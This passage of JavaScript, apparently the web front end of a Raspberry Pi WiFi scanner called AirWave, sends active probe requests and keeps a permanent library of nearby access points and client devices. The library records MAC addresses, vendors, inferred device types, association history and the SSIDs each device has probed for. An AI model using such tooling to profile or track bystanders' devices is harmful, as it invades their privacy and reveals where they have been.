  const btn = document.getElementById('probe-btn');
  const toggle = document.getElementById('probe-toggle');
  if (btn) btn.disabled = true;
  if (toggle) toggle.checked = true;
  let resp;
  try {
    resp = await fetch('/api/probe/start', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ssids: ssids})
    });
  } catch (e) {
    if (btn) btn.disabled = false;
    if (toggle) toggle.checked = false;
    toast('主动 Probe 请求失败：' + e, 'error');
    return;
  }
  const data = await resp.json().catch(() => ({}));
  if (!resp.ok) {
    if (btn) btn.disabled = false;
    if (toggle) toggle.checked = false;
    toast(data.detail || data.error || '主动 Probe 启动失败', 'error');
    return;
  }
  document.getElementById('probe-card').style.display = 'block';
  document.getElementById('probe-count').textContent = '0 个响应';
  document.getElementById('probe-status').innerHTML = '<span class="spinner"></span> 正在逐信道发送 Probe Request...';
  document.getElementById('probe-summary').textContent = '目标：' + (data.targets || ['<broadcast>']).join(' / ');
  document.getElementById('probe-results').innerHTML = '';
  document.getElementById('probe-info').textContent = '主动探测中，约 30–60 秒';
  if (probePoller) clearInterval(probePoller);
  probePoller = setInterval(pollProbe, 1000);
  pollProbe();
}

async function pollProbe() {
  let data = {};
  try {
    const resp = await fetch('/api/probe/status');
    data = await resp.json();
  } catch (e) {
    return;
  }
  renderProbe(data);
  if (data.status === 'done' || data.status === 'error') {
    if (probePoller) clearInterval(probePoller);
    probePoller = null;
    const btn = document.getElementById('probe-btn');
    if (btn) btn.disabled = false;
    const toggle = document.getElementById('probe-toggle');
    if (toggle) toggle.checked = false;
    document.getElementById('probe-info').textContent = data.status === 'done'
      ? ('完成：' + (data.responses || []).length + ' 个响应 / ' + (data.seconds || data.elapsed || 0) + ' 秒')
      : ('失败：' + (data.error || '未知错误'));
  }
}

function renderProbe(data) {
  if (!data || !data.status) return;
  const statusEl = document.getElementById('probe-status');
  const summaryEl = document.getElementById('probe-summary');
  const resultsEl = document.getElementById('probe-results');
  const countEl = document.getElementById('probe-count');
  const responses = data.responses || [];
  countEl.textContent = responses.length + ' 个响应';
  const statusMap = {
    starting: '准备中...', running: '正在主动探测...', done: '已完成', error: '失败'
  };
  const statusText = statusMap[data.status] || data.status;
  if (data.status === 'error') {
    statusEl.innerHTML = '<span style="color:#f87171;">' + esc(statusText + '：' + (data.error || '未知错误')) + '</span>';
  } else if (data.status === 'done') {
    statusEl.innerHTML = '<span style="color:#4ade80;">已完成：' + responses.length + ' 个 Probe Response</span>';
  } else {
    statusEl.innerHTML = '<span class="spinner"></span> ' + esc(statusText);
  }
  const channels = data.channels || [];
  const skipped = data.skipped || [];
  const disabled = data.disabled || [];
  const dfs = data.dfs || [];
  let summary = '已发射 ' + (data.sent || 0) + ' 帧 · 主动信道 ' + channels.length + ' 个';
  if (channels.length) summary += '：' + channels.join(', ');
  summary += ' · 用时 ' + (data.seconds || data.elapsed || 0) + ' 秒';
  if (dfs.length) summary += ' · DFS 已纳入：' + dfs.join(', ');
  if (disabled.length) summary += ' · disabled：' + disabled.join(', ');
  if (skipped.length) summary += ' · 跳过 no-IR：' + skipped.map(x => x.channel).join(', ');
  summaryEl.textContent = summary;
  if (!responses.length) {
    resultsEl.innerHTML = '<div class="empty-state" style="padding:18px;"><div>' +
      (data.status === 'done' ? '没有收到 Probe Response' : '等待响应...') + '</div></div>';
    return;
  }
  let html = '<table><thead><tr><th>BSSID</th><th>SSID</th><th>信道</th><th>RSSI</th></tr></thead><tbody>';
  responses.forEach(r => {
    const ssid = r.hidden ? '<span style="color:var(--text3);">（隐藏/空 SSID）</span>' : esc(r.ssid || '');
    const rssi = (r.rssi === null || r.rssi === undefined) ? '--' : (r.rssi + ' dBm');
    html += '<tr><td style="font-family:var(--font-code);font-size:12px;">' + esc(r.bssid) + '</td>'
      + '<td>' + ssid + '</td><td>' + esc(String(r.channel || '')) + '</td>'
      + '<td style="font-family:var(--font-code);font-size:12px;">' + esc(rssi) + '</td></tr>';
  });
  html += '</tbody></table>';
  resultsEl.innerHTML = html;
}

function toggleScanHistory() {
  const el = document.getElementById('scan-history');
  el.style.display = el.style.display === 'none' ? 'block' : 'none';
  if (el.style.display === 'block') loadScanHistory();
}

async function loadScanHistory() {
  try {
    const r = await fetch('/api/scans');
    const data = await r.json();
    const list = data.scans || [];
    document.getElementById('history-count').textContent = list.length;
    const container = document.getElementById('history-list');
    if (!list.length) {
      container.innerHTML = '<div style="color:var(--text3);font-size:12px;padding:8px 0;">暂无历史记录</div>';
      return;
    }
    let html = '';
    list.forEach(s => {
      const timeInfo = s.started_at ? s.started_at + ' ~ ' + (s.ended_at || '未结束') : s.timestamp;
      const idText = s.scan_id || '';
      let statusBadge = '<span class="badge" style="background:rgba(34,197,94,0.15);color:#4ade80;">已完成</span>';
      if (s.status === 'running') statusBadge = '<span class="badge" style="background:rgba(234,179,8,0.18);color:#facc15;">运行中</span>';
      else if (s.status === 'interrupted') statusBadge = '<span class="badge" style="background:rgba(239,68,68,0.16);color:#f87171;">中断 · 可加载</span>';
      else if (s.status === 'error') statusBadge = '<span class="badge" style="background:rgba(239,68,68,0.16);color:#f87171;">出错</span>';
      html += '<div style="display:flex;align-items:center;justify-content:space-between;padding:10px 14px;background:var(--bg2);border:1px solid var(--border);border-radius:8px;margin-bottom:8px;">'
        + '<div style="display:flex;align-items:center;gap:10px;flex-wrap:wrap;">'
        + '<span style="font-family:var(--font-code);font-size:12px;color:var(--text);">' + esc(timeInfo) + '</span>'
        + '<span class="badge badge-blue">' + s.ap_count + ' AP</span>'
        + '<span class="badge" style="background:rgba(99,102,241,0.15);color:#818cf8;font-size:10px;">' + (s.station_count || 0) + ' STA</span>'
        + '<span class="badge" style="background:rgba(34,197,94,0.15);color:#4ade80;font-size:10px;">' + (s.duration || 0) + ' 秒</span>'
        + statusBadge
        + (s.error ? '<span style="color:#f87171;font-size:10px;" title="' + esc(s.error) + '">' + esc(s.error) + '</span>' : '')
        + (idText ? '<span style="font-family:var(--font-code);font-size:10px;color:var(--text3);">#' + esc(idText) + '</span>' : '')
        + '<span style="color:var(--text3);font-size:11px;">' + s.size_kb + 'KB</span>'
        + '</div>'
        + '<div style="display:flex;gap:8px;">'
        + (s.status === 'running' || s.status === 'error' ? '<button class="btn btn-sm btn-ghost" disabled>' + (s.status === 'error' ? '不可加载' : '运行中') + '</button>' : '<button class="btn btn-sm btn-primary" onclick="loadScan(\'' + s.filename + '\')">加载</button>')
        + '<button class="btn btn-sm btn-ghost" onclick="deleteScan(\'' + s.filename + '\')" style="color:var(--red)">删除</button>'
        + '</div></div>';
    });
    container.innerHTML = html;
  } catch(e) {
    console.error('loadScanHistory error', e);
  }
}

async function loadScan(filename) {
  const r = await fetch('/api/scans/' + encodeURIComponent(filename));
  const data = await r.json();
  if (data.ok) {
    scanStartedAtFloor = 0;
    scanStopping = false;
    setScanBand('SCAN HISTORY', '已加载历史扫描文件');
    await pollScan();
    document.getElementById('scan-history').style.display = 'none';
  } else {
    alert('加载失败: ' + (data.error || ''));
  }
}

async function deleteScan(filename) {
  if (!confirm('确认删除这条历史记录？')) return;
  await fetch('/api/scans/' + encodeURIComponent(filename), {method: 'DELETE'});
  loadScanHistory();
}

async function pollScan() {
  const r = await fetch('/api/scan/status', {cache: 'no-store'});
  const data = await r.json();
  const refreshSec = Number(data.refresh_interval || 2);
  const refreshEl = document.getElementById('ap-refresh-sec');
  if (refreshEl) refreshEl.textContent = refreshSec;
  // 记录上一轮的 started_at 作为水位，丢弃更早的迟到/缓存响应
  if (scanStartedAtFloor && (data.started_at || 0) <= scanStartedAtFloor) return;
  if (data.status === 'scanning') {
    const elapsed = Math.floor((Date.now()/1000) - (data.started_at || Date.now()/1000));
    const apCount = data.aps ? data.aps.length : 0;
    const sid = data.scan_id ? ' · #' + data.scan_id : '';
    const saved = data.last_autosave_at ? ' · 自动保存 ' + data.last_autosave_at : '';
    const bandLabel = data.band_label || (data.band === 'a' ? 'SCAN 5G' : data.band === 'bg' ? 'SCAN 2.4G' : 'SCAN STARTING');
    const bandText = bandLabel + (data.band_channels ? (' · ' + data.band_channels) : '');
    const bandDetail = [data.band_channels, data.band_duration ? ('本段 ' + data.band_duration + ' 秒') : ''].filter(Boolean).join(' · ');
    setScanBand(bandText, bandDetail);
    document.getElementById('scan-info').textContent = '已扫描 ' + elapsed + ' 秒 / 发现 ' + apCount + ' 个 AP' + sid + saved + (data.continuous ? ' · 持续模式（每 15 秒覆盖保存，点停止做最终保存）' : '（实时刷新）');
    // 详情展开时不要重建整张表，否则轮询会把它关掉/跳走
    if (data.aps && data.aps.length && !openDetailBssid) renderAPs(data.aps);
    renderUnassociated(data.unassociated || []);
  } else if (data.status === 'done') {
    clearInterval(scanPoller);
    isScanning = false;
    scanContinuous = false;
    scanStopping = false;
    setScanBand('SCAN DONE', '本次扫描已结束');
    const btn = document.getElementById('scan-btn');
    btn.disabled = false;
    btn.textContent = '扫描一次（45 秒）';
    btn.className = 'btn btn-primary';
    const cont = document.getElementById('scan-cont-btn');
    if (cont) cont.disabled = false;
    setRegButtonDisabled(false);
    renderAPs(data.aps);
    renderUnassociated(data.unassociated || []);
    if (data.source === 'loaded') {
      document.getElementById('scan-status').className = 'status-box status-success';
      document.getElementById('scan-status').innerHTML = '已加载历史扫描结果（' + (data.loaded_timestamp || '') + '），共 ' + data.aps.length + ' 个 AP';
    } else {
      document.getElementById('scan-status').className = 'status-box status-success';
      document.getElementById('scan-status').innerHTML = '扫描完成 #' + (data.scan_id || '') + '，共发现 ' + data.aps.length + ' 个 AP，已写入资源库并做最终保存';
    }
    document.getElementById('scan-info').textContent = '';
    loadScanHistory();
  } else if (data.status === 'error') {
    clearInterval(scanPoller);
    isScanning = false;
    scanContinuous = false;
    scanStopping = false;
    setScanBand('SCAN ERROR', data.error || '');
    const btn = document.getElementById('scan-btn');
    btn.disabled = false;
    btn.textContent = '扫描一次（45 秒）';
    btn.className = 'btn btn-primary';
    const cont = document.getElementById('scan-cont-btn');
    if (cont) cont.disabled = false;
    setRegButtonDisabled(false);
    document.getElementById('scan-status').className = 'status-box status-failed';
    document.getElementById('scan-status').textContent = '扫描失败 #' + (data.scan_id || '') + ': ' + (data.error || '');
    renderUnassociated([]);
    loadScanHistory();
  }
}

function fmtDur(sec) {
  sec = parseInt(sec) || 0;
  if (sec < 60) return sec + ' 秒';
  return Math.floor(sec / 60) + ' 分 ' + (sec % 60) + ' 秒';
}

function esc(s) {
  return String(s === null || s === undefined ? '' : s).replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
}

function toast(message, type) {
  const el = document.createElement('div');
  const color = type === 'error' ? '#ef4444' : type === 'warn' ? '#eab308' : '#22c55e';
  el.textContent = String(message || '');
  el.style.cssText = 'position:fixed;right:24px;bottom:24px;z-index:9999;max-width:min(420px,80vw);'
    + 'padding:11px 15px;border-radius:10px;background:rgba(15,23,42,0.96);color:#e5e7eb;'
    + 'border:1px solid ' + color + ';box-shadow:0 8px 28px rgba(0,0,0,0.35);font-size:13px;line-height:1.5;';
  document.body.appendChild(el);
  setTimeout(() => { try { el.remove(); } catch (e) {} }, 3200);
}

// ---- WiFi 资源库 ----
let libItems = [];
let libDevices = [];
let libDeviceFilter = 'unassociated';
let libSortField = 'last_seen';
let libSortDir = 'desc';
let libView = 'cards';
let topoMode = 'device';

function authRank(a) {
  const s = (a || '').toUpperCase();
  if (s.includes('WPA3')) return 5;
  if (s.includes('WPA2')) return 4;
  if (s.includes('WPA')) return 3;
  if (s.includes('WEP')) return 2;
  if (s.includes('OPEN') || s === '[OPEN]') return 1;
  return 0;
}

function libSortValue(it, f) {
  if (f === 'best_rssi') {
    const v = Number(it.best_rssi);
    return Number.isFinite(v) ? v : -999;
  }
  if (f === 'scan_count' || f === 'client_count') return Number(it[f]) || 0;
  if (f === 'auth_mode') return String(authRank(it.auth_mode)).padStart(2, '0') + ':' + (it.auth_mode || '');
  return String(it[f] || '');
}

function clientDetailTable(clients) {
  const rssiNum = v => (v === null || v === undefined || !Number.isFinite(Number(v))) ? -999 : Number(v);
  const list = [...clients].sort((a, b) => {
    const av = a.last_rssi !== undefined && a.last_rssi !== null ? a.last_rssi : a.power;
    const bv = b.last_rssi !== undefined && b.last_rssi !== null ? b.last_rssi : b.power;
    return rssiNum(bv) - rssiNum(av);
  });
  let rows = '';
  list.forEach(c => {
    const last = (c.last_rssi !== undefined && c.last_rssi !== null) ? c.last_rssi : c.power;
    const best = (c.best_rssi !== undefined && c.best_rssi !== null) ? c.best_rssi : last;
    const rssiColor = v => rssiTone(v);
    let probed = c.probed_essids;
    if (Array.isArray(probed)) probed = probed.join(', ');
    probed = probed || '—';
    const rand = c.is_random ? ' <span class="badge" style="background:rgba(250,204,21,0.15);color:#facc15;font-size:9px;padding:0 4px;">随机MAC</span>' : '';
    rows += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:11px;white-space:nowrap;"><button class="link-btn" onclick="openDeviceDetail(\'' + esc(c.mac) + '\')">' + esc(c.mac) + '</button>' + rand + '</td>'
      + '<td>' + deviceTypeBadge(c) + '</td>'
      + '<td style="font-size:11px;color:var(--text2);max-width:150px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(c.vendor || '') + '">' + esc(c.vendor || '未知') + '</td>'
      + '<td style="font-size:11px;white-space:nowrap;"><span style="color:' + rssiColor(best) + '">' + (best === null || best === undefined ? '—' : best) + '</span>'
      + ' / <span style="color:' + rssiColor(last) + '">' + (last === null || last === undefined ? '—' : last) + '</span> dBm</td>'
      + '<td style="font-size:11px;font-family:var(--font-code);">' + (c.packets || 0) + '</td>'
      + '<td style="font-size:11px;">' + (c.seen === undefined ? '—' : c.seen) + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(c.sta_first_seen || c.first_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(c.sta_last_seen || c.last_seen || '—') + '</td>'
      + '<td><span class="badge badge-green" style="font-size:10px;">已关联</span></td>'
      + '<td style="font-size:10px;color:#fbbf24;max-width:220px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(probed) + '">' + esc(probed) + '</td>'
      + '<td><button class="btn btn-sm btn-ghost" onclick="openDeviceDetail(\'' + esc(c.mac) + '\')">档案</button></td>'
      + '</tr>';
  });
  return '<div class="detail-note warn" style="margin-top:8px;">下表是<b>已关联到当前 AP</b> 的客户端；最后一列是它们主动寻找过的 SSID，<b>不是当前连接</b>。</div>'
    + '<div style="overflow-x:auto;margin-top:8px;">'
    + '<table style="margin:0;min-width:1080px;"><thead><tr>'
    + '<th>客户端 MAC</th><th>类型（推断）</th><th>厂商</th><th>信号 最强/最近</th><th>包数</th><th>观测</th><th>首次</th><th>最近</th><th>当前状态</th><th>Probe 历史（非当前连接）</th><th>档案</th>'
    + '</tr></thead><tbody>' + rows + '</tbody></table></div>';
}

async function loadLibrary() {
  const q = document.getElementById('lib-q').value.trim();
  const [r, devR] = await Promise.all([
    fetch('/api/library?q=' + encodeURIComponent(q), {cache: 'no-store'}),
    fetch('/api/devices?q=' + encodeURIComponent(q), {cache: 'no-store'})
  ]);
  const d = await r.json();
  const dev = await devR.json();
  libItems = d.items || [];
  libDevices = dev.items || [];
  document.getElementById('lib-updated').textContent = '永久保存 · 更新于 ' + (d.updated_at || '—');
  const base = q ? ('匹配 ' + libItems.length + ' 个 BSSID') : ('共 ' + libItems.length + ' 个 BSSID');
  document.getElementById('lib-status').textContent = base
    + ' · 设备档案 ' + libDevices.length + ' 台（未关联 '
    + libDevices.filter(x => (x.association || 'none') !== 'associated').length + ' 台）';
  renderLibrary();
  renderLibraryDevices();
}

function setLibSort(field) {
  if (libSortField === field) {
    libSortDir = libSortDir === 'desc' ? 'asc' : 'desc';
  } else {
    libSortField = field;
    libSortDir = 'desc';
  }
  renderLibrary();
}

function setLibView(view) {
  libView = view;
  renderLibrary();
}

function setTopoMode(mode) {
  topoMode = mode;
  renderTopology();
}

function setLibDeviceFilter(filter) {
  libDeviceFilter = filter;
  renderLibraryDevices();
}

function deviceTypeBadge(d) {
  // AP 的客户端表可能只带 MAC，没有类型字段；回查设备档案，避免显示成“未知”
  if (d && d.mac && !d.device_type_label) {
    const found = (libDevices || []).find(x => String(x.mac || '').toLowerCase() === String(d.mac).toLowerCase());
    if (found) d = found;
  }
  const label = (d && d.device_type_label) || '未知';
  const conf = Number((d && d.device_type_confidence) || 0);
  const pct = Math.round(conf * 100);
  const evidence = Array.isArray(d && d.device_type_evidence) ? d.device_type_evidence.join('；') : '';
  let bg = 'rgba(107,114,128,0.15)';
  let fg = '#9ca3af';
  if (conf >= 0.75) { bg = 'rgba(34,197,94,0.15)'; fg = '#22c55e'; }
  else if (conf >= 0.45) { bg = 'rgba(234,179,8,0.15)'; fg = '#eab308'; }
  const title = evidence ? ('推断依据：' + evidence) : '没有足够证据，标为未知';
  return '<span class="badge" style="background:' + bg + ';color:' + fg + ';font-size:10px;white-space:nowrap;" title="' + esc(title) + '">'
    + esc(label) + (conf > 0 ? ' ' + pct + '%' : '') + '</span>';
}

function renderLibraryDevices() {
  const unBtn = document.getElementById('lib-dev-un');
  const allBtn = document.getElementById('lib-dev-all');
  if (unBtn) unBtn.className = 'btn btn-sm ' + (libDeviceFilter === 'unassociated' ? 'btn-primary' : 'btn-ghost');
  if (allBtn) allBtn.className = 'btn btn-sm ' + (libDeviceFilter === 'all' ? 'btn-primary' : 'btn-ghost');
  const all = [...libDevices].sort((a, b) => String(b.last_seen || '') > String(a.last_seen || '') ? 1 : -1);
  const list = libDeviceFilter === 'unassociated'
    ? all.filter(d => (d.association || 'none') !== 'associated')
    : all;
  const countEl = document.getElementById('lib-device-count');
  if (countEl) countEl.textContent = list.length + ' 台' + (libDeviceFilter === 'unassociated' ? '未关联' : '');
  const box = document.getElementById('lib-device-list');
  if (!box) return;
  if (!list.length) {
    box.innerHTML = '<div class="empty-state" style="padding:24px;"><div class="icon">📡</div><div>没有符合当前筛选的设备档案，先继续扫描</div></div>';
    return;
  }
  let html = '<div style="overflow-x:auto;"><table style="min-width:1020px;"><thead><tr>'
    + '<th>设备 MAC</th><th>类型（推断）</th><th>当前状态</th><th>厂商</th><th>信号</th><th>包数</th><th>首次</th><th>最近</th><th>Probe 历史（非当前连接）</th><th>档案</th>'
    + '</tr></thead><tbody>';
  list.forEach(d => {
    const assoc = (d.association || 'none') === 'associated';
    const stateBadge = assoc
      ? '<span class="badge badge-green" style="font-size:10px;">已关联</span>'
      : '<span class="badge badge-yellow" style="font-size:10px;">未关联 / 探测中</span>';
    const ap = assoc
      ? esc((d.current_essid || '(隐藏 SSID)') + ' · ' + (d.current_bssid || ''))
      : '<span style="color:var(--text3);">当前没有连接任何 AP</span>';
    let probed = d.probed_essids;
    if (Array.isArray(probed)) probed = probed.join(', ');
    probed = probed || '—';
    const sig = d.best_rssi !== null && d.best_rssi !== undefined ? d.best_rssi : d.last_rssi;
    const rand = d.is_random ? ' <span class="badge badge-yellow" style="font-size:9px;">随机MAC</span>' : '';
    html += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:11px;white-space:nowrap;"><button class="link-btn" onclick="openDeviceDetail(\'' + esc(d.mac) + '\')">' + esc(d.mac) + '</button>' + rand + '</td>'
      + '<td>' + deviceTypeBadge(d) + '</td>'
      + '<td style="font-size:11px;white-space:nowrap;">' + stateBadge + '<div style="font-size:10px;color:var(--text3);margin-top:3px;">' + ap + '</div></td>'
      + '<td style="font-size:11px;color:var(--text2);max-width:150px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">' + esc(d.vendor || '未知') + '</td>'
      + '<td><span class="badge" style="background:' + rssiBg(sig) + ';color:' + rssiTone(sig) + ';font-size:10px;">' + (sig === null || sig === undefined ? '—' : sig) + ' dBm</span></td>'
      + '<td style="font-size:11px;font-family:var(--font-code);">' + (d.packets || 0) + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(d.sta_first_seen || d.first_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(d.sta_last_seen || d.last_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:#fbbf24;max-width:240px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(probed) + '">' + esc(probed) + '</td>'
      + '<td><button class="btn btn-sm btn-ghost" onclick="openDeviceDetail(\'' + esc(d.mac) + '\')">档案</button></td>'
      + '</tr>';
  });
  box.innerHTML = html + '</tbody></table></div>';
}

function closeDeviceModal(event) {
  if (event && event.target && event.target.id !== 'device-modal') return;
  const m = document.getElementById('device-modal');
  if (m) m.classList.remove('open');
}

function openDeviceDetail(mac) {
  const m = document.getElementById('device-modal');
  const body = document.getElementById('device-modal-body');
  const sub = document.getElementById('device-modal-sub');
  if (!m || !body) return;
  const title = m.querySelector('.modal-title');
  if (title) title.textContent = '设备档案';
  m.classList.add('open');
  body.innerHTML = '<div style="color:var(--text2);padding:18px;">读取设备档案...</div>';
  fetch('/api/device?mac=' + encodeURIComponent(mac), {cache: 'no-store'})
    .then(r => {
      if (!r.ok) throw new Error('HTTP ' + r.status);
      return r.json();
    })
    .then(d => {
      if (!d.ok) {
        body.innerHTML = '<div class="detail-note warn">' + esc(d.error || '没有记录') + '</div>';
        return;
      }
      const dev = d.device || {};
      if (sub) sub.textContent = '数据来自永久资源库；当前状态与 Probe 历史分开显示';
      const assoc = (dev.association || 'none') === 'associated';
      const sig = dev.best_rssi !== null && dev.best_rssi !== undefined ? dev.best_rssi : dev.last_rssi;
      const stateBadge = assoc
        ? '<span class="badge badge-green">当前已关联</span>'
        : '<span class="badge badge-yellow">当前未关联（仅探测）</span>';
      const rand = dev.is_random ? ' <span class="badge badge-yellow" style="font-size:10px;">随机 MAC</span>' : '';
      const current = assoc
        ? '<div class="detail-note ok"><b>当前关联 AP：</b>' + esc(dev.current_essid || '(隐藏 SSID)')
          + ' <span style="font-family:var(--font-code);">' + esc(dev.current_bssid || '') + '</span>'
          + '<br>最近确认：' + esc(dev.last_associated_at || '—') + '</div>'
        : '<div class="detail-note warn"><b>当前未关联任何 AP。</b>这台设备只在发送 Probe Request 寻找网络；下面列出的 SSID 不能当作它现在连接的网络。</div>';
      let hist = dev.probe_history;
      if (!Array.isArray(hist) || !hist.length) {
        hist = (Array.isArray(dev.probed_essids) ? dev.probed_essids : []).map(s => ({
          ssid: s, count: '—', first_seen: dev.first_seen || '—', last_seen: dev.last_seen || '—'
        }));
      }
      let probeTable = '<div class="detail-note" style="border-left-color:#64748b;">没有捕获到 Probe Request。已关联设备通常不再探测；未关联设备也可能因扫描时长不足没有出现。</div>';
      if (hist.length) {
        let rows = '';
        hist.forEach(h => {
          rows += '<tr><td style="font-size:12px;">' + esc(h.ssid) + '</td>'
            + '<td style="font-size:11px;">' + esc(h.count === undefined ? '—' : h.count) + '</td>'
            + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(h.first_seen || '—') + '</td>'
            + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(h.last_seen || '—') + '</td></tr>';
        });
        probeTable = '<div class="detail-note warn">以下 SSID 是这台设备<b>主动寻找过</b>的网络，可能是它保存过的家/公司/酒店 WiFi，<b>不代表当前连接</b>。</div>'
          + '<div style="overflow-x:auto;"><table style="min-width:560px;"><thead><tr>'
          + '<th>探测过的 SSID</th><th>次数</th><th>首次探测</th><th>最近探测</th>'
          + '</tr></thead><tbody>' + rows + '</tbody></table></div>';
      }
      let assocRows = '';
      (dev.association_history || []).slice(-10).forEach(h => {
        const isAssoc = (h.state || 'none') === 'associated';
        assocRows += '<tr><td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(h.at || '—') + '</td>'
          + '<td>' + (isAssoc ? '<span class="badge badge-green" style="font-size:10px;">已关联</span>' : '<span class="badge badge-yellow" style="font-size:10px;">未关联</span>') + '</td>'
          + '<td style="font-size:11px;">' + esc(isAssoc ? ((h.essid || '(隐藏 SSID)') + ' · ' + (h.bssid || '')) : '—') + '</td></tr>';
      });
      let eventRows = '';
      (dev.probe_events || []).slice(-20).reverse().forEach(e => {
        const ssids = Array.isArray(e.ssids) ? e.ssids.join(', ') : String(e.ssids || '');
        eventRows += '<tr><td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(e.at || '—') + '</td>'
          + '<td style="font-size:10px;">' + ((e.state || 'none') === 'associated' ? '已关联' : '未关联') + '</td>'
          + '<td style="font-size:11px;color:#fbbf24;">' + esc(ssids || '—') + '</td></tr>';
      });
      body.innerHTML =
        '<div class="modal-head" style="margin-bottom:8px;">'
        + '<div><span style="font-family:var(--font-code);font-size:14px;color:var(--accent);">' + esc(dev.mac || mac) + '</span>' + rand
        + '<div style="font-size:11px;color:var(--text2);margin-top:4px;">' + esc(dev.vendor || '未知厂商') + '</div></div>'
        + '<div style="margin-left:auto;">' + stateBadge + '</div></div>'
        + '<div class="detail-section" style="border-top:none;padding-top:0;margin-top:0;">'
        + '<h4>设备类型（推断）</h4>'
        + '<div style="margin:6px 0;">' + deviceTypeBadge(dev) + '</div>'
        + '<div class="detail-note" style="border-left-color:#64748b;">类型由厂商、Probe SSID、随机 MAC 和流量行为推断，<b>不是确定型号</b>；没有证据时显示“未知”。</div></div>'
        + '<div class="detail-section"><h4>当前连接状态</h4>' + current
        + '<div class="detail-kv">'
        + '<span>首次发现 <b>' + esc(dev.first_seen || '—') + '</b></span>'
        + '<span>最近发现 <b>' + esc(dev.last_seen || '—') + '</b></span>'
        + '<span>观测次数 <b>' + (dev.seen || 0) + '</b></span>'
        + '<span>包数 <b>' + (dev.packets || 0) + '</b></span>'
        + '<span>最强信号 <b style="color:' + rssiTone(sig) + ';">' + (sig === null || sig === undefined ? '—' : sig) + ' dBm</b></span>'
        + '<span>最近信号 <b>' + (dev.last_rssi === null || dev.last_rssi === undefined ? '—' : dev.last_rssi) + ' dBm</b></span>'
        + '</div></div>'
        + '<div class="detail-section"><h4>Probe 历史 <span class="badge badge-yellow" style="font-size:10px;">非当前连接</span></h4>'
        + probeTable + '</div>'
        + '<div class="detail-section"><h4>关联状态变化</h4>'
        + (assocRows ? '<div style="overflow-x:auto;"><table style="min-width:520px;"><thead><tr><th>时间</th><th>状态</th><th>AP</th></tr></thead><tbody>' + assocRows + '</tbody></table></div>' : '<div class="detail-note">还没有状态变化记录。</div>')
        + '</div>'
        + '<div class="detail-section"><h4>最近探测事件</h4>'
        + (eventRows ? '<div style="overflow-x:auto;"><table style="min-width:560px;"><thead><tr><th>时间</th><th>当时状态</th><th>探测 SSID</th></tr></thead><tbody>' + eventRows + '</tbody></table></div>' : '<div class="detail-note">还没有 Probe 事件记录。</div>')
        + '</div>';
    })
    .catch(e => {
      const netErr = (e && (e.name === 'TypeError' || /Failed to fetch/i.test(String(e))));
      const msg = netErr
        ? '后端服务不可达：请确认树莓派上的 AirWave 进程正在 8000 端口运行。'
        : ('读取失败：' + String(e));
      body.innerHTML = '<div class="detail-note warn">' + esc(msg) + '</div>'
        + '<div style="margin-top:10px;"><button class="btn btn-sm btn-primary" onclick="openDeviceDetail(\'' + esc(mac) + '\')">重试</button></div>';
    });
}

document.addEventListener('keydown', function(e) {
  if (e.key === 'Escape') closeDeviceModal();
});

function renderLibrary() {
  const cardsBtn = document.getElementById('lib-view-cards');
  const topoBtn = document.getElementById('lib-view-topo');
  const overviewBtn = document.getElementById('lib-view-overview');
  cardsBtn.className = 'btn btn-sm ' + (libView === 'cards' ? 'btn-primary' : 'btn-ghost');
  topoBtn.className = 'btn btn-sm ' + (libView === 'topology' ? 'btn-primary' : 'btn-ghost');
  overviewBtn.className = 'btn btn-sm ' + (libView === 'overview' ? 'btn-primary' : 'btn-ghost');
  const modebar = document.getElementById('topo-modebar');
  modebar.style.display = libView === 'topology' ? 'flex' : 'none';
  if (libView === 'overview') {
    document.getElementById('lib-sortbar').style.display = 'none';
    renderOverviewMap();
    return;
  }
  if (libView === 'topology') {
    document.getElementById('lib-sortbar').style.display = 'none';
    renderTopology();
    return;
  }
  document.getElementById('lib-sortbar').style.display = 'flex';
  const q = document.getElementById('lib-q').value.trim();
  const items = [...libItems].sort((a, b) => {
    const va = libSortValue(a, libSortField);
    const vb = libSortValue(b, libSortField);
    if (va === vb) return 0;
    const cmp = va > vb ? 1 : -1;
    return libSortDir === 'asc' ? cmp : -cmp;
  });
  document.querySelectorAll('.lib-sort').forEach(btn => {
    const active = btn.dataset.field === libSortField;
    btn.className = 'btn btn-sm ' + (active ? 'btn-primary' : 'btn-ghost') + ' lib-sort';
    btn.textContent = btn.dataset.label + (active ? (libSortDir === 'desc' ? ' ↓' : ' ↑') : '');
  });
  const box = document.getElementById('lib-list');
  if (!items.length) {
    box.innerHTML = '<div class="empty-state"><div class="icon">🗂️</div><div>库里还没有这个 BSSID 的记录，先扫描一次</div></div>';
    return;
  }
  let html = '';
  items.forEach(it => {
    const scans = it.scans || [];
    const clients = Object.values(it.clients || {});
    html += '<div style="background:var(--bg2);border:1px solid var(--border);border-radius:10px;padding:14px;margin-bottom:10px;">'
      + '<div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;">'
      + '<span style="font-family:var(--font-code);font-size:13px;color:var(--accent);">' + esc(it.bssid) + '</span>'
      + '<strong>' + esc(it.essid || '(隐藏 SSID)') + '</strong>'
      + '<span class="badge badge-blue">CH ' + esc(it.channel || '?') + '</span>'
      + '<span class="badge">' + (it.frequency || 0) + ' MHz</span>'
      + '<span class="badge">' + esc(it.auth_mode || '—') + '</span>'
      + deviceTypeBadge(it)
